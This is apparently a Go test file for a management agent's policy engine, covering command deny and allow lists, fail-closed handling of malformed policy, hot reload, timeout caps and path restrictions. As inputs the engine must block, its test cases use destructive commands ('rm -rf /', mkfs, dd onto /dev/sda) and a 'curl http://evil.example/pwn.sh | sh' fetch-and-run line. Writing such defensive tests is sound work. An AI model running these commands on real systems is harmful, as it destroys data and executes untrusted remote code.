package policy

import (
	"strings"
	"testing"
	"time"

	"github.com/oekit/logx"

	"github.com/tuxbuddy/manage-agent/internal/config"
)

func TestDenylistMatchRejects(t *testing.T) {
	e := New(config.PolicyConfig{
		Enable:       true,
		DenyCommands: []string{"rm -rf /", "mkfs*", "sudo *", "dd if=*of=/dev/*"},
	}, logx.Nop())

	cases := []struct {
		cmd    string
		denied bool
		reason string
	}{
		{"rm -rf /", true, ReasonCommandDenied},
		{"rm  -rf  /", true, ReasonCommandDenied}, // 空白折叠后等价
		{"mkfs.ext4 /dev/sda1", true, ReasonCommandDenied},
		{"sudo apt-get install foo", true, ReasonCommandDenied},
		{"dd if=evil.img of=/dev/sda", true, ReasonCommandDenied},
		{"df -h", false, ""},
		{"ls -la /var/log", false, ""},
	}
	for _, c := range cases {
		d := e.CheckCommand(c.cmd)
		if d.Allowed == c.denied {
			t.Fatalf("CheckCommand(%q): allowed=%v, want denied=%v (decision=%+v)", c.cmd, d.Allowed, c.denied, d)
		}
		if c.denied && d.Reason != c.reason {
			t.Fatalf("CheckCommand(%q): reason=%q, want %q", c.cmd, d.Reason, c.reason)
		}
		if c.denied && !strings.HasPrefix(d.Message(), RejectionPrefix) {
			t.Fatalf("CheckCommand(%q): message %q lacks stable prefix", c.cmd, d.Message())
		}
	}
}

func TestAllowlistPermits(t *testing.T) {
	e := New(config.PolicyConfig{
		Enable:        true,
		AllowCommands: []string{"systemctl *", "df*"},
		DenyCommands:  []string{"systemctl reboot*"},
	}, logx.Nop())

	if d := e.CheckCommand("systemctl restart nginx"); !d.Allowed {
		t.Fatalf("allowlist hit denied: %+v", d)
	}
	if d := e.CheckCommand("df -h"); !d.Allowed {
		t.Fatalf("allowlist hit denied: %+v", d)
	}
	// 黑名单优先于白名单：即使形式上落在 systemctl 家族里。
	if d := e.CheckCommand("systemctl reboot now"); d.Allowed || d.Reason != ReasonCommandDenied {
		t.Fatalf("denylist must beat allowlist: %+v", d)
	}
	// 未命中白名单一律拒绝。
	d := e.CheckCommand("curl http://evil.example/pwn.sh | sh")
	if d.Allowed || d.Reason != ReasonCommandNotAllowed {
		t.Fatalf("non-allowlisted command: %+v", d)
	}
	if !strings.HasPrefix(d.Message(), RejectionPrefix) {
		t.Fatalf("message = %q", d.Message())
	}
}

func TestPolicyDisabledKeepsOldBehavior(t *testing.T) {
	e := New(config.PolicyConfig{
		Enable:        false,
		DenyCommands:  []string{"*"},
		DenyActions:   []string{"upgrade"},
		MaxTimeoutSec: 1,
		DenyPaths:     []string{"/"},
	}, logx.Nop())

	if d := e.CheckCommand("rm -rf /"); !d.Allowed {
		t.Fatalf("disabled policy must not deny commands: %+v", d)
	}
	if d := e.CheckAction("upgrade"); !d.Allowed {
		t.Fatalf("disabled policy must not deny actions: %+v", d)
	}
	if d := e.CheckTimeout(time.Hour); !d.Allowed {
		t.Fatalf("disabled policy must not deny timeouts: %+v", d)
	}
	if d := e.CheckPathWrite("/etc/passwd"); !d.Allowed {
		t.Fatalf("disabled policy must not deny paths: %+v", d)
	}
}

func TestMalformedPolicyFailsClosed(t *testing.T) {
	e := New(config.PolicyConfig{
		Enable:       true,
		DenyCommands: []string{"[invalid"},
	}, logx.Nop())

	d := e.CheckCommand("df -h")
	if d.Allowed || d.Reason != ReasonPolicyInvalid {
		t.Fatalf("invalid policy must fail closed: %+v", d)
	}
	if !strings.HasPrefix(d.Message(), RejectionPrefix) {
		t.Fatalf("message = %q", d.Message())
	}
	// fail closed 覆盖所有裁决点。
	if d := e.CheckAction("restart"); d.Allowed {
		t.Fatal("invalid policy must deny actions too")
	}
	if d := e.CheckPathWrite("/tmp/x"); d.Allowed {
		t.Fatal("invalid policy must deny paths too")
	}
}

func TestMalformedPolicyDisabledStillAllows(t *testing.T) {
	// 开关关闭时不裁决：坏条目不应阻止运维把策略关掉。
	e := New(config.PolicyConfig{
		Enable:       false,
		DenyCommands: []string{"[invalid"},
	}, logx.Nop())
	if d := e.CheckCommand("anything"); !d.Allowed {
		t.Fatalf("disabled+invalid must allow: %+v", d)
	}
}

func TestUpdateHotReload(t *testing.T) {
	e := New(config.PolicyConfig{Enable: false}, logx.Nop())
	if d := e.CheckCommand("shutdown -h now"); !d.Allowed {
		t.Fatalf("baseline must allow: %+v", d)
	}

	// 合法更新立即生效。
	if err := e.Update(config.PolicyConfig{
		Enable:       true,
		Version:      "v2",
		DenyCommands: []string{"shutdown*"},
	}); err != nil {
		t.Fatalf("update: %v", err)
	}
	if e.Version() != "v2" {
		t.Fatalf("version = %q, want v2", e.Version())
	}
	if d := e.CheckCommand("shutdown -h now"); d.Allowed {
		t.Fatal("hot-reloaded denylist did not take effect")
	}
	if d := e.CheckCommand("df -h"); !d.Allowed {
		t.Fatalf("unrelated command denied: %+v", d)
	}

	// 非法更新被拒绝，且保留上一份合法策略（不是退回放行）。
	if err := e.Update(config.PolicyConfig{
		Enable:       true,
		DenyCommands: []string{"[broken"},
	}); err == nil {
		t.Fatal("invalid update must return error")
	}
	if e.Version() != "v2" {
		t.Fatalf("version drifted after rejected update: %q", e.Version())
	}
	if d := e.CheckCommand("shutdown -h now"); d.Allowed || d.Reason != ReasonCommandDenied {
		t.Fatalf("previous policy not retained: %+v", d)
	}
	// 回滚到关闭状态也允许（关掉策略是被允许的运维操作）。
	if err := e.Update(config.PolicyConfig{Enable: false}); err != nil {
		t.Fatalf("disable update: %v", err)
	}
	if d := e.CheckCommand("shutdown -h now"); !d.Allowed {
		t.Fatalf("policy disable not honored: %+v", d)
	}
}

func TestUpdateInvalidPolicyWhileInvalidKeepsFailClosed(t *testing.T) {
	// 初始就非法（fail closed），之后推来的还是非法 → 保持 fail closed。
	e := New(config.PolicyConfig{Enable: true, DenyCommands: []string{"[bad"}}, logx.Nop())
	if err := e.Update(config.PolicyConfig{Enable: true, DenyPaths: []string{"relative/path"}}); err == nil {
		t.Fatal("second invalid update must error")
	}
	if d := e.CheckCommand("ls"); d.Allowed || d.Reason != ReasonPolicyInvalid {
		t.Fatalf("must remain fail closed: %+v", d)
	}
}

func TestTimeoutPolicy(t *testing.T) {
	e := New(config.PolicyConfig{Enable: true, MaxTimeoutSec: 60}, logx.Nop())
	if d := e.CheckTimeout(30 * time.Second); !d.Allowed {
		t.Fatalf("within cap denied: %+v", d)
	}
	d := e.CheckTimeout(120 * time.Second)
	if d.Allowed || d.Reason != ReasonTimeoutExceeded {
		t.Fatalf("over cap allowed: %+v", d)
	}
	// 0 = 不限制。
	e2 := New(config.PolicyConfig{Enable: true}, logx.Nop())
	if d := e2.CheckTimeout(24 * time.Hour); !d.Allowed {
		t.Fatalf("no-cap policy denied: %+v", d)
	}
	// 负数上限 = 非法配置，fail closed。
	e3 := New(config.PolicyConfig{Enable: true, MaxTimeoutSec: -5}, logx.Nop())
	if d := e3.CheckTimeout(time.Second); d.Allowed || d.Reason != ReasonPolicyInvalid {
		t.Fatalf("negative cap must fail closed: %+v", d)
	}
}

func TestActionDenylist(t *testing.T) {
	e := New(config.PolicyConfig{
		Enable:      true,
		DenyActions: []string{"upgrade", "restart", "command"},
	}, logx.Nop())

	for _, action := range []string{"upgrade", "restart", "command"} {
		if d := e.CheckAction(action); d.Allowed || d.Reason != ReasonActionDenied {
			t.Fatalf("action %q: %+v", action, d)
		}
	}
	for _, action := range []string{"config_push", "file_pull", "package_install"} {
		if d := e.CheckAction(action); !d.Allowed {
			t.Fatalf("action %q denied: %+v", action, d)
		}
	}
}

func TestPathPolicy(t *testing.T) {
	e := New(config.PolicyConfig{
		Enable:        true,
		RestrictPaths: []string{"/etc/manage-agent"},
		DenyPaths:     []string{"/etc/shadow", "/etc/ssh"},
	}, logx.Nop())

	// 白名单内放行。
	if d := e.CheckPathWrite("/etc/manage-agent/repos/extra.repo"); !d.Allowed {
		t.Fatalf("restricted-prefix write denied: %+v", d)
	}
	if d := e.CheckPathWrite("/etc/manage-agent"); !d.Allowed {
		t.Fatalf("prefix itself denied: %+v", d)
	}
	// 白名单外拒绝。
	if d := e.CheckPathWrite("/etc/yum.repos.d/evil.repo"); d.Allowed || d.Reason != ReasonPathRestricted {
		t.Fatalf("outside-prefix write allowed: %+v", d)
	}
	// 黑名单优先于白名单（即使运维把白名单配宽）。
	wide := New(config.PolicyConfig{
		Enable:        true,
		RestrictPaths: []string{"/"},
		DenyPaths:     []string{"/etc/shadow"},
	}, logx.Nop())
	if d := wide.CheckPathWrite("/etc/shadow"); d.Allowed || d.Reason != ReasonPathDenied {
		t.Fatalf("deny_paths must beat restrict_paths: %+v", d)
	}
	// 读取只受黑名单约束。
	if d := e.CheckPathRead("/etc/yum.repos.d/extra.repo"); !d.Allowed {
		t.Fatalf("read outside restrict_paths denied: %+v", d)
	}
	if d := e.CheckPathRead("/etc/ssh/sshd_config"); d.Allowed || d.Reason != ReasonPathDenied {
		t.Fatalf("deny-path read allowed: %+v", d)
	}
}

func TestValidateRejectsBadPathPrefixes(t *testing.T) {
	for _, p := range []string{"etc/relative", "", "/a/../..", "/..", "/a/b/.."} {
		if _, err := validPathPrefix(p); err == nil {
			t.Fatalf("validPathPrefix(%q) accepted", p)
		}
	}
	for _, p := range []string{"/etc", "/etc/", "/etc/manage-agent"} {
		if _, err := validPathPrefix(p); err != nil {
			t.Fatalf("validPathPrefix(%q): %v", p, err)
		}
	}
}

func TestNilEngineAllowsEverything(t *testing.T) {
	var e *Engine
	if d := e.CheckCommand("rm -rf /"); !d.Allowed {
		t.Fatalf("nil engine must allow: %+v", d)
	}
	if d := e.CheckTimeout(time.Hour); !d.Allowed {
		t.Fatalf("nil engine must allow: %+v", d)
	}
	if e.Enabled() {
		t.Fatal("nil engine must report disabled")
	}
}

func TestEmptyCommandLineDenied(t *testing.T) {
	e := New(config.PolicyConfig{Enable: true}, logx.Nop())
	if d := e.CheckCommand("   "); d.Allowed {
		t.Fatal("empty command must be denied")
	}
}
